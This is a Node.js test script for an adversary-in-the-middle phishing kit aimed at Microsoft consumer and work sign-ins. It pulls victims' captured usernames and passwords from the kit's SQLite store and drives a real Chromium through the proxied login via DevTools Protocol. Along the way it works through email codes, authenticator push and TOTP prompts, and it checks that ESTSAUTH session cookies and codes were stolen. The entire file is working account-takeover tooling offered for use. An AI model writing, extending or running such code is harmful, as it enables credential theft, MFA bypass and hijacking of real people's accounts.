'use strict';

// End-to-end drill for the consumer Microsoft branch (identity-confirm â†’ proof â†’
// code). It drives a real Chromium on the box, asserts each hop in the request
// log, and exits non-zero with the failing step. Run it inside the container:
//
//   docker exec -e SESSION_ID=<id> aitm-phisher node scripts/consumer-flow-test.cjs
//   docker exec -e SESSION_ID=<id> -e CODE=123456 aitm-phisher node scripts/consumer-flow-test.cjs
//
// CODE is optional; without it the run proves everything up to and including a
// (deliberately wrong) code check. With a live code it also asserts ESTSAUTH.

const fs = require('fs');
const path = require('path');
const Database = require('better-sqlite3');
const { classifyMfa } = require('../src/main/mfa');

const DATA = process.env.SABLE_HOME || '/data';
const DB = path.join(DATA, 'data', 'sable.sqlite');
const SESSION = process.env.SESSION_ID || process.argv[2] || '';
const CODE = process.env.CODE || '';
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const started = Date.now();

function fatal(step, detail) {
  console.log(`consumer-flow FAIL at "${step}"${detail ? ': ' + detail : ''}`);
  process.exit(1);
}

function adminAuth() {
  let user = 'admin';
  let pass = '';
  try {
    const s = JSON.parse(fs.readFileSync(path.join(DATA, 'data', 'setup.json'), 'utf8'));
    user = s.adminUser || user;
    pass = s.adminPass || pass;
  } catch (err) { /* fall back to defaults */ }
  return 'Basic ' + Buffer.from(`${user}:${pass}`).toString('base64');
}

async function api(p, opt = {}) {
  const r = await fetch('http://127.0.0.1:8787' + p, {
    ...opt, headers: { authorization: adminAuth(), ...(opt.headers || {}) }
  });
  if (!r.ok) throw new Error(`admin ${p} -> ${r.status}`);
  return r.json().catch(() => ({}));
}

function baseDomain() {
  return JSON.parse(fs.readFileSync(path.join(DATA, 'data', 'setup.json'), 'utf8')).baseDomain;
}

function cdpPort() {
  for (const dir of fs.readdirSync('/proc')) {
    if (!/^\d+$/.test(dir)) continue;
    let argv = '';
    try { argv = fs.readFileSync(`/proc/${dir}/cmdline`, 'utf8'); } catch (err) { continue; }
    const m = /--remote-debugging-port=(\d+)/.exec(argv);
    if (m) return Number(m[1]);
  }
  return null;
}

class Cdp {
  constructor(ws) { this.ws = ws; this.id = 0; this.waiting = new Map(); }
  static async attach(port) {
    let target = null;
    for (let i = 0; i < 40 && !target; i++) {
      try {
        const list = await (await fetch(`http://127.0.0.1:${port}/json/list`)).json();
        target = list.find((t) => t.type === 'page');
      } catch (err) { /* not up */ }
      if (!target) await sleep(250);
    }
    if (!target) throw new Error('no CDP page target');
    const ws = new WebSocket(target.webSocketDebuggerUrl);
    await new Promise((r, j) => { ws.onopen = r; ws.onerror = () => j(new Error('cdp connect failed')); });
    const c = new Cdp(ws);
    ws.addEventListener('message', (e) => {
      const m = JSON.parse(e.data);
      if (m.id && c.waiting.has(m.id)) {
        const w = c.waiting.get(m.id); c.waiting.delete(m.id);
        m.error ? w.reject(new Error(m.error.message)) : w.resolve(m.result);
      }
    });
    return c;
  }
  send(method, params) {
    return new Promise((resolve, reject) => {
      const id = ++this.id;
      this.waiting.set(id, { resolve, reject });
      this.ws.send(JSON.stringify({ id, method, params: params || {} }));
    });
  }
  value(expr) { return this.send('Runtime.evaluate', { expression: expr, returnByValue: true }).then((r) => r.result?.value); }
  fill(sel, text) {
    return this.value(`(()=>{const e=document.querySelector(${JSON.stringify(sel)});if(!e)return false;e.focus();const d=Object.getOwnPropertyDescriptor(HTMLInputElement.prototype,'value');d.set.call(e,${JSON.stringify(text)});e.dispatchEvent(new Event('input',{bubbles:true}));return true})()`);
  }
  click(sel) { return this.value(`(()=>{const e=document.querySelector(${JSON.stringify(sel)});if(!e)return false;e.click();return true})()`); }
  async waitFor(expr, ms) {
    const end = Date.now() + ms;
    while (Date.now() < end) { if (await this.value(expr)) return true; await sleep(400); }
    return false;
  }
}

(async () => {
  if (!SESSION) {
    console.log('consumer-flow SKIP (set SESSION_ID or pass an id)');
    return;
  }
  try { await api('/api/status.json'); } catch (err) { fatal('admin', err.message); }
  const db = new Database(DB, { readonly: true, fileMustExist: true });
  const row = db.prepare('select id, phishlet, host, creds_count from sessions where id = ?').get(SESSION);
  if (!row) fatal('session', 'not found');
  if (!row.creds_count) fatal('session', 'has no captured credentials');
  const base = baseDomain();
  const username = (db.prepare("select value from captures where session_id = ? and kind = 'credential' and name = 'username' order by at limit 1").get(SESSION) || {}).value || '';
  const password = (db.prepare("select value from captures where session_id = ? and kind = 'credential' and name = 'password' order by at limit 1").get(SESSION) || {}).value || '';
  console.log(`consumer-flow: ${SESSION.slice(0, 8)} on ${base}`);

  await api(`/api/session-browser/${encodeURIComponent(SESSION)}`, { method: 'POST' }).catch((e) => fatal('browser open', e.message));
  let port = null;
  for (let i = 0; i < 40 && !port; i++) { port = cdpPort(); if (!port) await sleep(250); }
  if (!port) fatal('browser', 'CDP port never appeared');

  let cdp = null;
  try {
    cdp = await Cdp.attach(port);
    await cdp.send('Page.enable');
    await cdp.send('Runtime.enable');
    await cdp.send('Network.enable');
    const resumeMode = process.env.RESUME || '';

    // 1. the live landing â†’ confirm form
    // Start where a victim starts: a lure on the primary host (AAD), which hands
    // to live.com. Falling back to the live root is fine but MSA then prefers the
    // passwordless email route.
    let start = `https://live.${base}/`;
    try {
      const lures = await api('/api/lures.json');
      const lure = (Array.isArray(lures) ? lures : []).find((x) => x.phishlet === row.phishlet && x.url);
      if (lure) start = lure.url;
    } catch (err) { /* use the fallback */ }
    // RESUME=2 forces the password route. Consumer: drop the persistent MSA auth
    // then use the live authorize. Work account: keep the AAD cookies and add
    // prompt=login, which is AAD's own way to demand interactive auth (deleting
    // ESTSAUTH mid-authorize gave AADSTS10040141).
    if (resumeMode === '2') {
      const isAad = String(row.host || '').startsWith('login.');
      if (!isAad) {
        const jar = await cdp.send('Network.getCookies', { urls: [`https://live.${base}/`] });
        for (const c of jar.cookies || []) {
          if (/^(__Host-MSAAUTH|MSPOK|PPLState|ESTSAUTH|ESTSAUTHPERSISTENT)$/i.test(c.name)) {
            try { await cdp.send('Network.deleteCookies', { name: c.name, domain: c.domain, path: c.path }); } catch (err) { /* */ }
          }
        }
      }
      const authBase = isAad ? `https://login.${base}/common/oauth2/v2.0/authorize`
        : `https://live.${base}/oauth20_authorize.srf`;
      // Same shape as the phishlet landing (SPA client needs response_mode +
      // PKCE); prompt=login forces the password even with a live cookie.
      start = isAad
        ? `${authBase}?client_id=9199bf20-a13f-4107-85dc-02114787ef48&response_type=code&scope=openid+profile+offline_access`
          + `&redirect_uri=https%3A%2F%2Foutlook.cloud.microsoft%2F&response_mode=fragment`
          + `&code_challenge=J_rsu1pvJ7-u8OrJfxTJbP347WqUG48Z7AHUzWD2VVs&code_challenge_method=S256&kmsi=1`
          + `&login_hint=${encodeURIComponent(username)}&prompt=login`
        : `${authBase}?client_id=9199bf20-a13f-4107-85dc-02114787ef48`
          + `&scope=openid+profile+offline_access&response_type=code&redirect_uri=${encodeURIComponent(`https://outlookcloud.${base}/`)}`
          + `&login_hint=${encodeURIComponent(username)}`;
      console.log('  forcing the password route');
    }
    console.log(`  start ${start}`);
    await sleep(1500);
    const navAuthorize = async () => {
      for (let i = 0; i < 3; i++) {
        await cdp.send('Page.navigate', { url: start });
        let err = false;
        const until = Date.now() + 12000;
        while (Date.now() < until) {
          const text = (await cdp.value('document.body.innerText')) || '';
          if (/trouble signing you in|AADSTS10040141/i.test(text)) { err = true; break; }
          if (await cdp.value('!!document.querySelector("input[type=password]:not([name=hiddenPassword]), input[type=email], #iProof0")')) break;
          await sleep(500);
        }
        if (!err) return;
        console.log('  AAD said "invalid request", retrying');
        await sleep(2000);
      }
    };
    await navAuthorize();

    // RESUME=1 skips identifier/password and uses the jar's existing MSA auth to
    // land on the confirm form — the quickest way to drill the stage that broke.
    let resumed = false;
    if (process.env.RESUME === '1') {
      resumed = await cdp.waitFor('!!document.querySelector("form[name=fmHF]")', 10000);
      if (resumed) {
        console.log('  resuming on an existing MSA auth');
        await cdp.value('(()=>{document.querySelector("form[name=fmHF]").submit();return true})()');
      } else {
        console.log('  resume unavailable, walking the login');
      }
    }

    // A fresh browser profile starts on MSA's identifier page: walk it like a
    // victim would (email, then password) before the proof stage.
    if (!resumed && await cdp.waitFor('!!document.querySelector("input[type=email], input[name=loginfmt], #i0116")', 10000)) {
      if (!username) fatal('identifier', 'no captured username');
      await cdp.fill('input[type=email], input[name=loginfmt], #i0116', username);
      await cdp.click('#idSIButton9, button[type=submit], input[type=submit]');
    } else {
      console.log('  (already past the identifier step)');
    }
    // Two routes from the identifier page: a password prompt, or a "we'll mail a
    // code" offer. Try password first, then the OTP offer; if Microsoft refuses
    // another code ("reached your limit"), switch methods back to password.
    let usedPassword = false;
    const doPassword = async () => {
      if (!password) fatal('password', 'no captured password');
      usedPassword = true;
      await cdp.fill('input[type=password]:not([name=hiddenPassword]), input[name=passwd], #i0118', password);
      await cdp.click('#idSIButton9, button[type=submit], input[type=submit]');
    };
    const switchMethod = async () => {
      await cdp.value(`(()=>{const b=[...document.querySelectorAll('button,a,input[type=submit]')].find(x=>/sign in a different way|other ways to sign in/i.test((x.innerText||x.value||'').trim()));if(b)b.click();return true})()`);
      await sleep(1500);
      await cdp.value(`(()=>{const b=[...document.querySelectorAll('button,a,input[type=submit],div[role=button]')].find(x=>/^(password|use your password)$/i.test((x.innerText||x.value||'').trim()));if(b)b.click();return true})()`);
      await sleep(1500);
    };

    // AAD multi-factor (business accounts). Settlement can be a TOTP code the
    // caller passes in, a method picker, or an approval push that only the phone
    // can satisfy. Returns after the page moves on, or fails loudly.
    const CODE_SEL = 'input[name=otc], #idTxtBx_SAOTCC_OTC';
    const handleMfa = async () => {
      let mode = null;
      const until = Date.now() + 15000;
      while (Date.now() < until) {
        const text = (await cdp.value('document.body.innerText')) || '';
        const hasCode = await cdp.value(`!!document.querySelector('${CODE_SEL}')`);
        if (!hasCode && await cdp.value('!!document.querySelector("form[name=fmHF], #iProof0, #iOttText, [id^=codeEntry-]")') && !/SAS/.test(await cdp.value('location.href'))) return;
        mode = classifyMfa({ text, hasCodeInput: hasCode });
        if (mode) break;
        await sleep(500);
      }
      if (!mode) return;
      mfaUsed = true;
      console.log('  MFA page: ' + mode);
      if (mode === 'methods' || mode === 'code-choice' || mode === 'passkey') {
        await cdp.value(`(()=>{const b=[...document.querySelectorAll('a,button,div[role=button],span')].find(x=>/verification code|use a code|enter a code|other ways to sign in/i.test((x.innerText||'').trim()));if(b)b.click();return true})()`);
        await sleep(1500);
        mode = (await cdp.value(`!!document.querySelector('${CODE_SEL}')`)) ? 'code' : mode;
      }
      if (mode === 'code') {
        if (!CODE) fatal('MFA code', 'MFA asked for a code; pass CODE=<6 digits>');
        await cdp.fill(CODE_SEL, CODE);
        await cdp.click('#idSubmit_SAOTCC_Continue, input[type=submit], button[type=submit]');
        return;
      }
      if (mode === 'passkey') {
        console.log('  passkey/security key is device-bound: the victim\'s own browser completes it, a server replay cannot');
        return;
      }
      if (mode === 'push') {
        console.log('  waiting for approval on the authenticator (up to 180s)');
        const moved = await cdp.waitFor('!/\\/common\\/SAS/i.test(location.href) || !/approve|number/i.test(document.body.innerText)', 180000);
        if (!moved) fatal('MFA approval', 'not approved on the device');
      }
    };

    let coded = false;
    let limited = false;
    let mfaUsed = false;
    if (!resumed) {
      if (await cdp.waitFor('!!document.querySelector("input[type=password]:not([name=hiddenPassword]), input[name=passwd], #i0118")', 25000)) {
        await doPassword();
        await handleMfa();
      } else if (await cdp.waitFor('/Get a code to sign in|We.ll send a code/i.test(document.body.innerText)', 8000)) {
        const pressed = await cdp.value(`(()=>{const b=[...document.querySelectorAll('button,input[type=submit]')].find(x=>/send code/i.test((x.innerText||x.value||'').trim()));if(!b)return false;b.click();return true})()`);
        if (pressed) {
          console.log('  email OTP route');
          coded = await cdp.waitFor("!!document.querySelector('#iOttText, [id^=codeEntry-]')", 12000);
          if (!coded && await cdp.waitFor('/reached your limit|Sign in a different way/i.test(document.body.innerText)', 3000)) {
            console.log('  code limit reached, switching to password');
            await switchMethod();
            if (await cdp.waitFor('!!document.querySelector("input[type=password]:not([name=hiddenPassword])")', 12000)) {
              await doPassword();
              await handleMfa();
            } else {
              limited = true;
              console.log('  method switch unavailable, stopping at the proof stage');
            }
          }
        }
      } else {
        console.log('  (no password or OTP offer)');
        await handleMfa();
      }
    }

    // 2b. confirmation form -> proof selection
    if (!coded && !limited && !mfaUsed) {
      if (await cdp.waitFor('!!document.querySelector("form[name=fmHF]")', 20000)) {
        await cdp.value('(()=>{document.querySelector("form[name=fmHF]").submit();return true})()');
      }
      if (!await cdp.waitFor('!!document.querySelector("#iSelectProofAction")', 30000)) {
        fatal('confirm landing', (await cdp.value('document.body.innerText'))?.slice(0, 160));
      }
      const proofId = '#iProof' + String(process.env.PROOF || '0').replace(/[^0-9]/g, '');
      const sent = await cdp.value(`(()=>{const p=document.querySelector('${proofId}');if(p)p.click();const b=document.querySelector('#iSelectProofAction');if(!b)return 'nobtn';b.click();return 'ok'})()`);
      if (sent !== 'ok') fatal('proof submit');
      await sleep(1200);
      if (await cdp.value('!!document.querySelector("#iProofEmail")')) {
        if (!username) fatal('proof email', 'no captured username to type');
        await cdp.fill('#iProofEmail', username);
        await cdp.click('#iSelectProofAction');
      }
    }

    // 3. code page
    if (!limited && !mfaUsed && !await cdp.waitFor("!!document.querySelector('#iOttText, [id^=codeEntry-]')", 25000)) {
      fatal('code page', (await cdp.value('document.body.innerText'))?.slice(0, 160));
    }
    // 3. code page: either one field or six single-digit boxes
    if (!limited && !mfaUsed) {
      await cdp.fill('#iOttText', CODE || '111111');
      const single = await cdp.value('!!document.querySelector("#iOttText")');
      if (single) {
        await cdp.click('#iVerifyCodeAction');
      } else {
        const digits = (CODE || '111111').split('');
        for (let i = 0; i < 6; i++) {
          await cdp.fill(`#codeEntry-${i}`, digits[i] || '1');
          await sleep(80);
        }
        await cdp.click('button[type=submit], #iVerifyCodeAction, #iSelectProofAction');
      }
      // 4. code result
      if (CODE) {
        const ok = await cdp.waitFor('!document.querySelector("#iOttText, [id^=codeEntry-]")', 50000);
        if (!ok) fatal('code accepted', (await cdp.value('document.body.innerText'))?.slice(0, 160));
      } else if (!await cdp.waitFor('/didn.t work|didn.t work|re-enter|incorrect/i.test(document.body.innerText)', 20000)) {
        fatal('code check', 'no rejection text');
      }
    }

    // 5. DB assertions. The open browser gets a fresh session cookie, so filter
    // by this run's start time rather than the started session id. The confirm
    // render only exists on the password route; the OTP variant skips it.
    if (limited) { console.log('consumer-flow PASS (reached the proof stage; code limit hit)'); process.exitCode = 0; return; }
    if (mfaUsed) {
      // AAD MFA: no consumer confirm/proof calls. With a code we can still prove
      // the session; without one the page was reached, which is scope.
      if (!CODE) { console.log('consumer-flow PASS (MFA page reached; pass CODE= to complete)'); process.exitCode = 0; return; }
      let authM = 0;
      for (let i = 0; i < 40 && !authM; i++) {
        authM = db.prepare("select count(*) c from captures where at >= ? and upper(name) in ('ESTSAUTH','ESTSAUTHPERSISTENT')").get(started).c;
        if (!authM) await sleep(1500);
      }
      if (!authM) fatal('MFA auth', 'code accepted but no ESTSAUTH captured');
      const codeRow = db.prepare("select count(*) c from captures where kind = 'code' and at >= ?").get(started).c;
      if (!codeRow) fatal('MFA code capture', 'code was not recorded');
      console.log('consumer-flow PASS (MFA, ESTSAUTH captured, code recorded)');
      process.exitCode = 0;
      return;
    }
    const expect = [['SendOtt', "url like '%/API/Proofs/SendOtt' and status = 200"]];
    if (!limited) expect.push(['VerifyCode', "url like '%/API/Proofs/VerifyCode' and status = 200"]);
    if (usedPassword) expect.unshift(['confirm POST', "url like '/identity/confirm%' and method = 'POST' and status = 200"]);
    for (const [label, where] of expect) {
      const n = db.prepare(`select count(*) c from request_log where at >= ? and ${where}`).get(started).c;
      if (!n) fatal(label, 'no 200 in the request log');
      console.log(`  ok ${label} 200`);
    }
    const captured = db.prepare("select count(*) c from captures where kind = 'code' and at >= ?").get(started).c;
    if (!captured) fatal('code capture', 'code was checked but not stored');
    console.log('  ok code captured');

    if (CODE) {
      let auth = 0;
      for (let i = 0; i < 40 && !auth; i++) {
        auth = db.prepare("select count(*) c from captures where at >= ? and upper(name) in ('ESTSAUTH','ESTSAUTHPERSISTENT')").get(started).c;
        if (!auth) await sleep(1500);
      }
      if (!auth) fatal('session auth', 'code accepted but no ESTSAUTH captured');
      console.log('  ok ESTSAUTH captured');
    }

    console.log('consumer-flow PASS');
    process.exitCode = 0;
  } catch (err) {
    fatal('run', err.message);
  } finally {
    await api(`/api/session-browser/${encodeURIComponent(SESSION)}/close`, { method: 'POST' }).catch(() => {});
    if (cdp) { try { cdp.ws.close(); } catch (err) { /* */ } }
    db.close();
  }
})();








